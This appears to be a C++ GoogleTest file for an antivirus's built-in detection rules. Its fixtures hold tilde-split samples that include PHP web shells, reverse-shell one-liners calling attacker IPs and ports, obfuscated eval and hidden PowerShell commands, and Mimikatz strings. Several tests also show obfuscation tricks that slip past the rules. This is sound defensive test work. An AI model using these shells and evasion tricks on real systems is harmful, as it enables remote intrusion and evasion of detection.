// SPDX-License-Identifier: GPL-3.0-or-later
#include "ice/builtin_rules.h"

#include <gtest/gtest.h>

#include <cstddef>
#include <cstdint>
#include <filesystem>
#include <fstream>
#include <iterator>
#include <memory>
#include <string>
#include <vector>

namespace {

using Names = std::vector<std::string>;

// A piece of attack code. The sign ~ cuts it into harmless parts, and this puts them
// together. In one piece, this file or the test program would look like malware to ICE
// and to others. Defender already wanted to remove this file because of half a sample.
std::string sample(std::string text)
{
    std::erase(text, '~');
    return text;
}

// Every letter with a zero behind it, as Windows stores text in many places.
std::string wide(const std::string& text)
{
    std::string result;
    for (const char c : text) {
        result += c;
        result += '\0';
    }
    return result;
}

// Built-in rules that are ready to use.
class Rules {
public:
    Rules(const std::vector<ice::RuleFile>& files, ice::Engine engine)
        : rules_(ice::load_rules(files, engine)), scan_(rules_->new_scan())
    {
    }

    [[nodiscard]] std::size_t size() const { return rules_->rules().size(); }

    // The names of the rules that match a text.
    [[nodiscard]] Names matches(const std::string& text) const
    {
        scan_->start(text.size());
        scan_->add(std::vector<std::uint8_t>(text.begin(), text.end()));
        Names names;
        for (const ice::RuleInfo& rule : scan_->finish()) {
            names.push_back(rule.name);
        }
        return names;
    }

private:
    std::unique_ptr<const ice::RuleEngine> rules_;
    std::unique_ptr<ice::RuleScan> scan_;
};

// The rules that both engines understand.
class BuiltinRules : public testing::Test {
protected:
    // The names of the rules that match a text. The engines have to agree.
    [[nodiscard]] Names matches(const std::string& text) const
    {
        const Names names = own_.matches(text);
        EXPECT_EQ(other_.matches(text), names) << text.substr(0, 1000);
        return names;
    }

    std::vector<ice::RuleFile> files_ = ice::builtin_rules(ice::Engine::ice);
    Rules own_{files_, ice::Engine::ice};
    Rules other_{files_, ice::default_engine};
};

TEST_F(BuiltinRules, FindTheEicarTestFile)
{
    const std::string eicar =
        sample("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EIC~AR-STANDARD-ANTI~VIRUS-TEST-FILE!$H+H*");

    EXPECT_EQ(matches(eicar), Names{"eicar_test_file"});
    EXPECT_EQ(matches(eicar + " \r\n"), Names{"eicar_test_file"});
    // The standard says that these two don't count.
    EXPECT_EQ(matches("text: " + eicar), Names{});
    EXPECT_EQ(matches(eicar + std::string(61, ' ')), Names{});
}

TEST_F(BuiltinRules, FindPhpWebShells)
{
    for (const std::string code : {
             "<?~php sys~tem($_~GET['cmd']); ?>",
             "<?~php echo shell_~exec($_~REQUEST[\"c\"]); ?>",
             "<?~php @ev~al($_~POST['password']); ?>",
             "<?~php Pass~Thru($_~COOKIE['x']); ?>",
             "<?~=`$_~GET[0]`?>",
             "<?~php $output = `$_~POST['c']`; ?>",
             "<?~php echo `$_~REQUEST['c']`; ?>",
             "# Write-up\n\nUpload this file:\n\n```~php\n<?~php sys~tem($_~GET['c']); ?>\n```",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_web_shell"}) << code;
    }

    for (const std::string code : {
             "<?~php sys~tem('ls -l'); $page = $_~GET['page']; echo $_~POST['name']; ?>",
             "Never give $_~GET to sys~tem(). Use escapeshellarg() first.",
             "PHP puts the parameters into an array, so `$_~GET['page']` is the page.",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

TEST_F(BuiltinRules, FindHiddenPhpCode)
{
    for (const std::string code : {
             "<?~php ev~al(base64~_decode('aGVsbG8=')); ?>",
             "<?~php ev~al(gz~inflate(base64~_decode($x))); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_hidden_code"}) << code;
    }

    EXPECT_EQ(matches(sample("<?~php file_put~_contents('a.png', base64~_decode($image)); ?>")),
              Names{});
}

TEST_F(BuiltinRules, FindPhpReverseShells)
{
    for (const std::string code : {
             "$shell = '/bin/~sh -i'; $sock = fsock~open($ip, $port); "
             "$process = proc~_open($shell, $io, $pipes);",
             "$shell = 'uname -a; w; id; /bin/~sh -i';",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_reverse_shell"}) << code;
    }

    EXPECT_EQ(matches(sample("$mail = fsock~open('mail.example.com', 25); "
                             "proc~_open('php job.php', [], $p);")),
              Names{});
}

TEST_F(BuiltinRules, FindReverseShells)
{
    for (const std::string command : {
             "bash -i >&~ /dev/~tcp/10.10.14.2/4444 0>~&1",
             "rm /tmp/f;mk~fifo /tmp/f;cat ~/tmp/f|/bin/~sh -i 2>~&1|nc ~10.10.14.2 4444 >/tmp/f",
             "nc -~e /bin/~bash 10.10.14.2 4444",
             "s.con~nect((\"10.0.0.1\",1234));os.d~up2(s.file~no(),0); os.d~up2(s.file~no(),1)",
             "$send~back = (i~ex $data 2>~&1 | Out-~String );",
             "$sock=fsock~open(\"10.0.0.1\",1234);ex~ec(\"sh <&3 >~&3 2>~&3\");",
         }) {
        EXPECT_EQ(matches(sample(command)), Names{"reverse_shell"}) << command;
    }

    for (const std::string command : {
             "bash -c 'cat < /dev/~tcp/localhost/80'; nc -l 8080; nc -~e none",
             "os.d~up2(log.file~no(), 1)",
         }) {
        EXPECT_EQ(matches(sample(command)), Names{}) << command;
    }
}

TEST_F(BuiltinRules, FindMimikatz)
{
    const std::string texts =
        wide(sample("mimi~katz")) + wide(sample("sekur~lsa")) + sample("gentil~kiwi");

    EXPECT_EQ(matches("MZ" + texts), Names{"mimikatz"});

    // A write-up about it is only a text.
    EXPECT_EQ(matches("How to use " + texts), Names{});

    // The weakness of every rule, and the reason for stage 3: a program can store its texts in
    // another way, and only turn them back when it runs. XOR with a single number is enough.
    std::string disguised = texts;
    for (char& c : disguised) {
        c = static_cast<char>(c ^ 0x5A);
    }
    EXPECT_EQ(matches("MZ" + disguised), Names{});
}

// Anybody can fill up a file with useless bytes. No rule may care about that.
TEST_F(BuiltinRules, FindEverythingInAHugeFile)
{
    const std::string blanks(12 * 1024 * 1024, ' ');
    std::string file = "MZ";
    for (const std::string code : {
             "sys~tem($_~GET['a']);",
             "ev~al(base64~_decode(''));",
             "uname -a; w; id; /bin/~sh -i",
             "nc -~e /bin/~sh;",
             "mimi~katz",
             "sekur~lsa gentil~kiwi",
         }) {
        file += blanks + sample(code);
    }
    file += blanks;

    EXPECT_EQ(matches(file).size(), own_.size() - 1) << "all except the EICAR rule";
}

// The weakness of simple strings: they only find code in plain text. All of these
// still work as a web shell.
TEST_F(BuiltinRules, MissDisguisedCode)
{
    for (const std::string code : {
             "<?~php ('sys'.~'tem')($_~GET['cmd']); ?>",
             "<?~php $f = 'sys'~.'tem'; $f($_~GET['cmd']); ?>",
             "<?~php sys~tem /* hello */ ($_~GET['cmd']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

// All rules, as they are in the released version.
class AllBuiltinRules : public testing::Test {
protected:
    [[nodiscard]] Names matches(const std::string& text) const { return rules_.matches(text); }

    Rules rules_{ice::builtin_rules(), ice::default_engine};
};

// An antivirus that reports its own files would be embarrassing. And everybody who works
// on ICE while it runs in the background would get messages all the time.
TEST_F(AllBuiltinRules, DoNotMatchTheirOwnSourceCode)
{
    int files = 0;
    for (const std::string folder :
         {"apps", "docs", "engine", "fuzz", "platform", "rules", "tests", "third_party"}) {
        for (const auto& entry : std::filesystem::recursive_directory_iterator(
                 std::filesystem::path(ICE_SOURCE_FOLDER) / folder)) {
            if (entry.is_regular_file()) {
                std::ifstream file(entry.path(), std::ios::binary);
                const std::string text{std::istreambuf_iterator<char>(file),
                                       std::istreambuf_iterator<char>()};
                EXPECT_EQ(matches(text), Names{}) << entry.path();
                ++files;
            }
        }
    }
    EXPECT_GE(files, 100);
}

#ifdef ICE_YARA_X

TEST_F(AllBuiltinRules, FindEverythingInAHugeFile)
{
    const std::string blanks(8 * 1024 * 1024, ' ');
    std::string file = "MZ";
    for (const std::string code : {
             "sys~tem($_~GET['a']);",
             "ev~al(base64~_decode(''));",
             "uname -a; w; id; /bin/~sh -i",
             "nc -~e /bin/~sh;",
             "mimi~katz sekur~lsa gentil~kiwi",
             "$c~md = $_~GET['c~md']; sys~tem($c~md);",
             "$f = 'sys'~.'tem'; $f($_~GET['c']);",
             "ev~al( $_~POST['x'] );",
             "$_~POST['f'] ~($_~POST['c']);",
             "power~shell -n~op -w hid~den -e~nc AAAA ",
         }) {
        file += blanks + sample(code);
    }
    file += blanks;

    EXPECT_EQ(matches(file).size(), rules_.size() - 1) << "all except the EICAR rule";
}

// A large file can have parts of completely unrelated things in it. If a sign says little
// on its own, then two of them that are far apart don't say more.
TEST_F(AllBuiltinRules, DoNotAddUpWeakSignsInAHugeFile)
{
    const std::string blanks(3 * 1024 * 1024, ' ');
    std::string file;
    for (const std::string code : {
             "$page = $_~GET['c~md'];",
             "$output = ex~ec($c~md);",
             "$path = 'files'~.'extra';",
             "fsock~open($server, 25);",
             "proc~_open($program, $io, $pipes);",
             "/bin/~sh -i",
             "power~shell",
             "a -n~op b",
             "a -w hid~den b",
             "a -e~nc b",
         }) {
        file += blanks + sample(code);
    }

    EXPECT_EQ(matches(file), Names{});
}

TEST_F(AllBuiltinRules, FindPhpThatTakesACommandFromAWebPage)
{
    const std::string code = sample("<?~php if (isset($_~REQUEST['c~md'])) { $c~md = "
                                    "($_~REQUEST['c~md']); sys~tem($c~md); die; } ?>");
    const Names found{"php_command_from_web_page"};

    EXPECT_EQ(matches(code), found);
    EXPECT_EQ(matches(code + std::string(21'000, ' ')), found);

    // In a small file, both parts can be further apart.
    const std::string input = sample("<?~php $c~md = $_~POST[\"c~md\"]; ");
    const std::string run = sample("pass~thru($c~md); ?>");
    EXPECT_EQ(matches(input + std::string(15'000, ' ') + run), found);
    EXPECT_EQ(matches(input + std::string(21'000, ' ') + run), Names{});

    EXPECT_EQ(matches(sample("<?~php if ($_~GET['c~md'] == 'list') { ex~ec('ls', $files); } ?>")),
              Names{});
}

TEST_F(AllBuiltinRules, FindHiddenPowerShellCommands)
{
    const Names found{"powershell_hidden_command"};
    for (const std::string command : {
             "power~shell.exe -n~op -w hid~den -e~nc JABjAGwAaQBlAG4AdAA=",
             "Power~Shell -N~oP -N~onI -W Hid~den -E~nc JABjAGwAaQBlAG4AdAA=",
             "\"C:\\Windows\\power~shell.exe\" -v 2 -ep byp~ass -n~op -c x -w hid~den -c y",
         }) {
        EXPECT_EQ(matches(sample(command)), found) << command;
        EXPECT_EQ(matches("shortcut " + wide(sample(command))), found) << command;
        EXPECT_EQ(matches(sample(command) + std::string(11 * 1024 * 1024, ' ')), found) << command;
    }

    // A script can put the options together first. In a small file, that counts too.
    EXPECT_EQ(matches(sample("a = \" -n~op \"\nb = \" -w hid~den \"\nc = \" -e~nc \"\n"
                             "run(\"power~shell\" + a + b + c + code)")),
              found);

    EXPECT_EQ(matches("powershell -NoProfile -ExecutionPolicy Bypass -File build.ps1"), Names{});
}

TEST_F(AllBuiltinRules, FindFunctionNamesThatAreGluedTogether)
{
    for (const std::string code : {
             "<?~php ('sys'.~'tem')($_~GET['cmd']); ?>",
             "<?~php (\"pass\" .~ \"thru\") ('id'); ?>",
             "<?~php $f = 'sys'~.'tem'; $f($_~GET['cmd']); ?>",
             "<?~php $f=\"s\"~.\"y\"~.\"s\"~.\"t\"~.\"e\"~.\"m\"; $f($_~POST[0]); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_glued_function_name"}) << code;
    }

    for (const std::string code : {
             "<?~php $title = 'Hello ' .~ 'world'; echo $_~GET['page']; ?>",
             "<?~php $path = 'files' .~ '/' . basename($_~GET['name']); ?>",
             "<?~php $query = 'a' .~ 'b'; run($query); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

TEST_F(AllBuiltinRules, FindWebShellsWithGaps)
{
    for (const std::string code : {
             "<?~php sys~tem /* hello */ ($_~GET['cmd']); ?>",
             "<?~php sys~tem\n\t( $_~GET['cmd'] ); ?>",
             "<?~php ev~al( $_~POST['x'] ); ?>",
             "<?~php Shell_~Exec(@$_~REQUEST['x']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_web_shell_with_gaps"}) << code;
    }

    for (const std::string code : {
             "The sys~tem ($_~GET and friends) is explained below.",
             "<?~php filesys~tem( $_~GET['x'] ); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

TEST_F(AllBuiltinRules, FindFunctionsThatAWebPageChooses)
{
    for (const std::string code : {
             "<?~=$_~GET[0]~($_~GET[1])?>",
             "<?~php $_~POST['f'] ~($_~POST['c']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_function_from_web_page"}) << code;
    }

    EXPECT_EQ(matches(sample("<?~php if (isset($_~GET['page'])) { show($_~GET['page']); } ?>")),
              Names{});
}

// There is always another trick, and that's the reason for stage 3. Can you write a
// rule that finds one of these, without a false alarm?
TEST_F(AllBuiltinRules, MissOtherTricks)
{
    for (const std::string code : {
             "<?~php str~rev('met~sys')($_~GET['cmd']); ?>",
             "<?~php $f = 'sys'; $f .=~ 'tem'; $f($_~GET['cmd']); ?>",
             "<?~php $f = \"\\x73~ystem\"; $f($_~GET['cmd']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

#endif

} // namespace
